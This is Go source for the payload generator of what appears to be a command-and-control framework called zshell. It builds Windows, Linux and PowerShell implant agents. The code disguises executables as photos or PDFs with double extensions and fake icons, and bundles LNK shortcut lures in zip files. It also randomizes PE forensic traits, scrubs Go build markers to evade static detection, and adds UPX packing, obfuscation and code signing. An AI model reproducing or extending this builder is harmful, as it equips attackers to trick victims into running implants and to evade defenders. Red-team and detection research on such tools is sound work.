package payload

import (
	"archive/zip"
	"bytes"
	"context"
	"debug/pe"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"text/template"
)

// GenerateWindowsEXE builds the Windows agent EXE (only via Generate page) using the embedded agent source + ldflags injection.
func GenerateWindowsEXE(ctx context.Context, cfg ImplantConfig, outputDir string) (string, error) {
	if err := ctx.Err(); err != nil {
		return "", err
	}
	dataDir := filepath.Dir(outputDir)
	profile := NormalizeImplantConfig(&cfg, dataDir)
	if err := ValidateImplantBuild("windows", "exe", &cfg); err != nil {
		return "", err
	}
	plan, err := resolveAgentPlan(&cfg)
	if err != nil {
		return "", err
	}

	// Create temp build dir
	tmpDir, err := os.MkdirTemp("", "zshell-agent-*")
	if err != nil {
		return "", err
	}
	defer os.RemoveAll(tmpDir)

	// Make outputDir absolute to avoid issues with cmd.Dir
	if !filepath.IsAbs(outputDir) {
		if abs, err := filepath.Abs(outputDir); err == nil {
			outputDir = abs
		}
	}
	goCmd := getGoCmd()
	if goCmd == "" {
		return "", fmt.Errorf("go executable not found in PATH. Install Go from https://go.dev/dl/ or set the GO_BINARY environment variable")
	}

	// Write agent source files from embed (supports agent.go + platform-specific agent_*.go)
	if err := extractAgentSources(payloadFS, tmpDir, plan); err != nil {
		return "", err
	}

	// Reuse the repository module graph when available; this avoids a network
	// dependent `go mod tidy` for every build and keeps agent dependencies
	// aligned with the server's pinned versions.
	if err := prepareAgentModule(ctx, goCmd, tmpDir, "windows", false, plan, cfg.Win7Compat); err != nil {
		return "", err
	}

	ldflags, blob, sKey := buildLdflags(cfg, profile, "windows")

	// Output filename — honor disguise: photo.jpg.exe / doc.pdf.exe / ...
	outName := cfg.Filename
	if outName == "" {
		// Empty form values are legal; never let two concurrent builds share a
		// default output path.
		outName = uniqueBuildName("zshell_agent", ".exe")
	}
	// Disguise filename via the shared helper (single source of truth).
	outName = ApplyDisguiseFilename(outName, cfg.DisguiseAs)
	// Strip any directory components so a user-supplied filename containing
	// ".." or an absolute path cannot write outside outputDir (A1).
	outName = safeBuildFileName(outName)

	// Windows icon / disguise handling (must be before go mod tidy so rsrc.syso
	// is in tmpDir). A requested icon/preset/disguise that cannot be embedded
	// is a build failure: silently shipping the default Go icon would defeat
	// the operator's explicit choice.
	resourceName := cfg.OriginalFilename
	if resourceName == "" {
		if cfg.Filename == "" {
			// Direct generator callers that let the server pick an output name
			// must not leak the internal build name into VersionInfo.
			resourceName = "agent.exe"
		} else {
			resourceName = outName
		}
	}
	if err := injectIconResource(tmpDir, cfg, resourceName); err != nil {
		return "", fmt.Errorf("resource injection failed: %w", err)
	}

	outPath, buildPath, err := prepareBuildOutput(outputDir, outName)
	if err != nil {
		return "", err
	}
	defer os.Remove(buildPath)

	goarch, err := resolveBuildArch("windows", cfg.Architecture)
	if err != nil {
		return "", err
	}
	if err := buildAgentBinary(ctx, goCmd, tmpDir, ldflags, buildPath, cfg.Obfuscate, "windows", goarch, blob, sKey, cfg.SelfCheck, cfg.Win7Compat); err != nil {
		return "", err
	}

	// Post-build: full per-build PE forensic randomization (must run before
	// self-check patch so the hash covers final bytes).
	if err := finalizePE(ctx, buildPath, cfg, goarch); err != nil {
		return "", err
	}

	// Optional UPX compression (also before the self-check patch).
	if err := maybeCompressUPX(ctx, buildPath, cfg, "exe"); err != nil {
		return "", err
	}

	// Static footprint scrub: erase Go build-info magic, linker build ID and
	// embedded goX.Y strings in place (length-preserving). Skipped when UPX
	// compressed the image: rewriting bytes inside a compressed payload would
	// corrupt it, and the markers are already hidden inside the packed stream.
	if !cfg.UPX {
		if _, err := hardenStaticFootprint(buildPath); err != nil {
			return "", err
		}
	}

	// Self-integrity: embed the SHA-256 of the finalized binary (must run after
	// stripping so the hash matches what the agent reads at runtime). For PE
	// this also pads the image to 8 bytes, so the later certificate table does
	// not introduce bytes the digest never covered.
	if cfg.SelfCheck {
		if err := patchSelfCheckHash(buildPath); err != nil {
			return "", err
		}
	}

	// Authenticode signing runs on the final bytes: after UPX (which rewrites
	// the image) and after self-check (whose PE-aware digest ignores the
	// checksum, security directory and certificate table that signing changes).
	// Validation below therefore covers exactly what is delivered.
	if err := ctx.Err(); err != nil {
		return "", err
	}
	if err := signPEIfRequested(buildPath, cfg); err != nil {
		return "", err
	}

	// Fail loudly (rather than deliver a corrupt binary) if the produced exe is
	// malformed, is not a GUI executable, still carries a debug directory, or
	// is the wrong architecture.
	if err := validatePEWith(buildPath, peExpect{
		Machine:             windowsMachine(goarch),
		Signed:              cfg.CodeSigningEnabled(),
		RequireDebugCleared: true,
		Subsystem:           pe.IMAGE_SUBSYSTEM_WINDOWS_GUI,
	}); err != nil {
		return "", fmt.Errorf("generated exe failed PE validation: %w", err)
	}

	if err := ctx.Err(); err != nil {
		return "", err
	}
	if err := commitBuildOutput(buildPath, outPath, 0755); err != nil {
		return "", err
	}
	if _, err := os.Stat(outPath); err != nil {
		return "", fmt.Errorf("build succeeded but no output file at %s: %w", outPath, err)
	}
	if cfg.LNKDisguise {
		return buildWindowsLNKZip(ctx, outPath, outputDir, cfg, os.ReadFile)
	}

	return outPath, nil
}

// buildWindowsLNKZip publishes an EXE/LNK pair as one ZIP. readFile is a
// parameter so failure cleanup can be tested without a toolchain build.
func buildWindowsLNKZip(ctx context.Context, outPath, outputDir string, cfg ImplantConfig, readFile func(string) ([]byte, error)) (string, error) {
	exeName := filepath.Base(outPath)
	lnkName := strings.TrimSuffix(exeName, ".exe")
	lnkName = strings.TrimSuffix(lnkName, ".EXE") + ".lnk"
	lnkPath := filepath.Join(outputDir, lnkName)
	if err := ctx.Err(); err != nil {
		_ = os.Remove(outPath)
		_ = os.Remove(lnkPath)
		return "", err
	}
	// A requested LNK delivery must not silently degrade to a bare EXE:
	// every bundling failure removes all loose and temporary artifacts.
	lnkData, err := BuildLnkForExeWithIcon(exeName, DisguiseLnkIcon(cfg.DisguiseAs, exeName))
	if err != nil {
		_ = os.Remove(outPath)
		_ = os.Remove(lnkPath)
		return "", fmt.Errorf("lnk bundle: create shortcut: %w", err)
	}
	if err := os.WriteFile(lnkPath, lnkData, 0600); err != nil {
		_ = os.Remove(outPath)
		_ = os.Remove(lnkPath)
		return "", fmt.Errorf("lnk bundle: write shortcut: %w", err)
	}
	// A zip-disguised payload is already named *.zip.exe; the bundle must not
	// stack a second archive suffix (a.zip.exe -> a.zip, not a.zip.zip).
	zipName := exeName
	if hasSuffixFold(zipName, ".exe") {
		zipName = zipName[:len(zipName)-len(".exe")]
	}
	if !hasSuffixFold(zipName, ".zip") {
		zipName += ".zip"
	}
	zipPath, tempZipPath, err := prepareBuildOutput(outputDir, zipName)
	if err != nil {
		_ = os.Remove(outPath)
		_ = os.Remove(lnkPath)
		return "", fmt.Errorf("lnk bundle: prepare zip: %w", err)
	}
	defer os.Remove(tempZipPath)
	committed := false
	cleanupFail := func(err error) (string, error) {
		_ = os.Remove(tempZipPath)
		if committed {
			_ = os.Remove(zipPath)
		}
		_ = os.Remove(outPath)
		_ = os.Remove(lnkPath)
		return "", fmt.Errorf("lnk bundle: %w", err)
	}
	zf, err := os.Create(tempZipPath)
	if err != nil {
		return cleanupFail(fmt.Errorf("create zip: %w", err))
	}
	zw := zip.NewWriter(zf)
	for _, p := range []string{outPath, lnkPath} {
		if err := ctx.Err(); err != nil {
			_ = zf.Close()
			return cleanupFail(err)
		}
		b, err := readFile(p)
		if err != nil {
			_ = zf.Close()
			return cleanupFail(fmt.Errorf("read %s: %w", p, err))
		}
		w, err := zw.Create(filepath.Base(p))
		if err != nil {
			_ = zf.Close()
			return cleanupFail(fmt.Errorf("zip entry %s: %w", p, err))
		}
		if _, err := w.Write(b); err != nil {
			_ = zf.Close()
			return cleanupFail(fmt.Errorf("zip write %s: %w", p, err))
		}
	}
	if err := ctx.Err(); err != nil {
		_ = zf.Close()
		return cleanupFail(err)
	}
	if err := zw.Close(); err != nil {
		_ = zf.Close()
		return cleanupFail(fmt.Errorf("zip close: %w", err))
	}
	if err := zf.Close(); err != nil {
		return cleanupFail(fmt.Errorf("file close: %w", err))
	}
	if err := ctx.Err(); err != nil {
		return cleanupFail(err)
	}
	if err := commitBuildOutput(tempZipPath, zipPath, 0600); err != nil {
		return cleanupFail(fmt.Errorf("commit zip: %w", err))
	}
	committed = true
	if err := os.Remove(outPath); err != nil {
		return cleanupFail(fmt.Errorf("remove executable: %w", err))
	}
	if err := os.Remove(lnkPath); err != nil {
		return cleanupFail(fmt.Errorf("remove shortcut: %w", err))
	}
	return zipPath, nil
}

// GeneratePowerShellSource returns the complete PowerShell agent source code
// after executing the external template. This is the single source of truth.
func GeneratePowerShellSource(cfg ImplantConfig, dataDir string) (string, error) {
	NormalizeImplantConfig(&cfg, dataDir)

	tmplContent, err := payloadFS.ReadFile("powershell_template.ps1")
	if err != nil {
		return "", fmt.Errorf("powershell template not found in embed: %w", err)
	}

	tmpl, err := template.New("ps1").Funcs(template.FuncMap{"ps": psEscape}).Parse(string(tmplContent))
	if err != nil {
		return "", err
	}

	var buf bytes.Buffer
	if err := tmpl.Execute(&buf, cfg); err != nil {
		return "", err
	}
	return buf.String(), nil
}

// GeneratePowerShell creates a .ps1 agent file on disk (only via Generate page).
// Internally uses the full template.
func GeneratePowerShell(cfg ImplantConfig, outputDir string) (string, error) {
	ps1Code, err := GeneratePowerShellSource(cfg, filepath.Dir(outputDir))
	if err != nil {
		return "", err
	}

	outName := cfg.Filename
	if outName == "" {
		outName = "zshell_agent.ps1"
	}
	outName = safeBuildFileName(outName)
	outPath := filepath.Join(outputDir, outName)
	if err := os.MkdirAll(outputDir, 0750); err != nil {
		return "", err
	}
	if err := os.WriteFile(outPath, []byte(ps1Code), 0600); err != nil {
		return "", err
	}
	return outPath, nil
}

// GenerateLinuxELF builds a Linux ELF agent binary via cross-compilation.
func GenerateLinuxELF(ctx context.Context, cfg ImplantConfig, outputDir string) (string, error) {
	if err := ctx.Err(); err != nil {
		return "", err
	}
	dataDir := filepath.Dir(outputDir)
	profile := NormalizeImplantConfig(&cfg, dataDir)
	if err := ValidateImplantBuild("linux", "elf", &cfg); err != nil {
		return "", err
	}
	plan, err := resolveAgentPlan(&cfg)
	if err != nil {
		return "", err
	}
	if cfg.UserAgent == defaultWindowsUA {
		cfg.UserAgent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"
	}

	tmpDir, err := os.MkdirTemp("", "zshell-agent-linux-*")
	if err != nil {
		return "", err
	}
	defer os.RemoveAll(tmpDir)

	if !filepath.IsAbs(outputDir) {
		if abs, err := filepath.Abs(outputDir); err == nil {
			outputDir = abs
		}
	}
	goCmd := getGoCmd()
	if goCmd == "" {
		return "", fmt.Errorf("go executable not found in PATH. Install Go from https://go.dev/dl/ or set the GO_BINARY environment variable")
	}

	if err := extractAgentSources(payloadFS, tmpDir, plan); err != nil {
		return "", err
	}

	if err := prepareAgentModule(ctx, goCmd, tmpDir, "linux", false, plan, cfg.Win7Compat); err != nil {
		return "", err
	}

	ldflags, blob, sKey := buildLdflags(cfg, profile, "linux")

	outName := cfg.Filename
	if outName == "" {
		outName = uniqueBuildName("zshell_agent", "")
	}
	// Linux binaries typically have no .exe
	if strings.HasSuffix(strings.ToLower(outName), ".exe") {
		outName = outName[:len(outName)-4]
	}
	outName = safeBuildFileName(outName)
	outPath, buildPath, err := prepareBuildOutput(outputDir, outName)
	if err != nil {
		return "", err
	}
	defer os.Remove(buildPath)

	goarch, err := resolveBuildArch("linux", cfg.Architecture)
	if err != nil {
		return "", err
	}
	if err := buildAgentBinary(ctx, goCmd, tmpDir, ldflags, buildPath, cfg.Obfuscate, "linux", goarch, blob, sKey, cfg.SelfCheck, cfg.Win7Compat); err != nil {
		return "", err
	}

	// Optional UPX compression (before the self-check patch below).
	if err := maybeCompressUPX(ctx, buildPath, cfg, "elf"); err != nil {
		return "", err
	}

	// Static footprint scrub (length-preserving, before the self-check hash).
	// Skipped for a UPX-packed image for the same reason as the Windows path.
	if !cfg.UPX {
		if _, err := hardenStaticFootprint(buildPath); err != nil {
			return "", err
		}
	}

	if cfg.SelfCheck {
		if err := patchSelfCheckHash(buildPath); err != nil {
			return "", err
		}
	}

	// Validate the final bytes (after UPX/self-check mutation) and reject a
	// wrong-architecture or malformed ELF before publishing it.
	if err := validateELF(buildPath, goarch); err != nil {
		return "", fmt.Errorf("generated elf failed ELF validation: %w", err)
	}

	if err := ctx.Err(); err != nil {
		return "", err
	}
	if err := commitBuildOutput(buildPath, outPath, 0755); err != nil {
		return "", err
	}
	if _, err := os.Stat(outPath); err != nil {
		return "", fmt.Errorf("build succeeded but no output file at %s: %w", outPath, err)
	}

	return outPath, nil
}

// Note: Agents are ONLY produced via the Generate page (EXE + PS1 + Linux ELF).
// The PS1 template lives in powershell_template.ps1 as the canonical implementation.
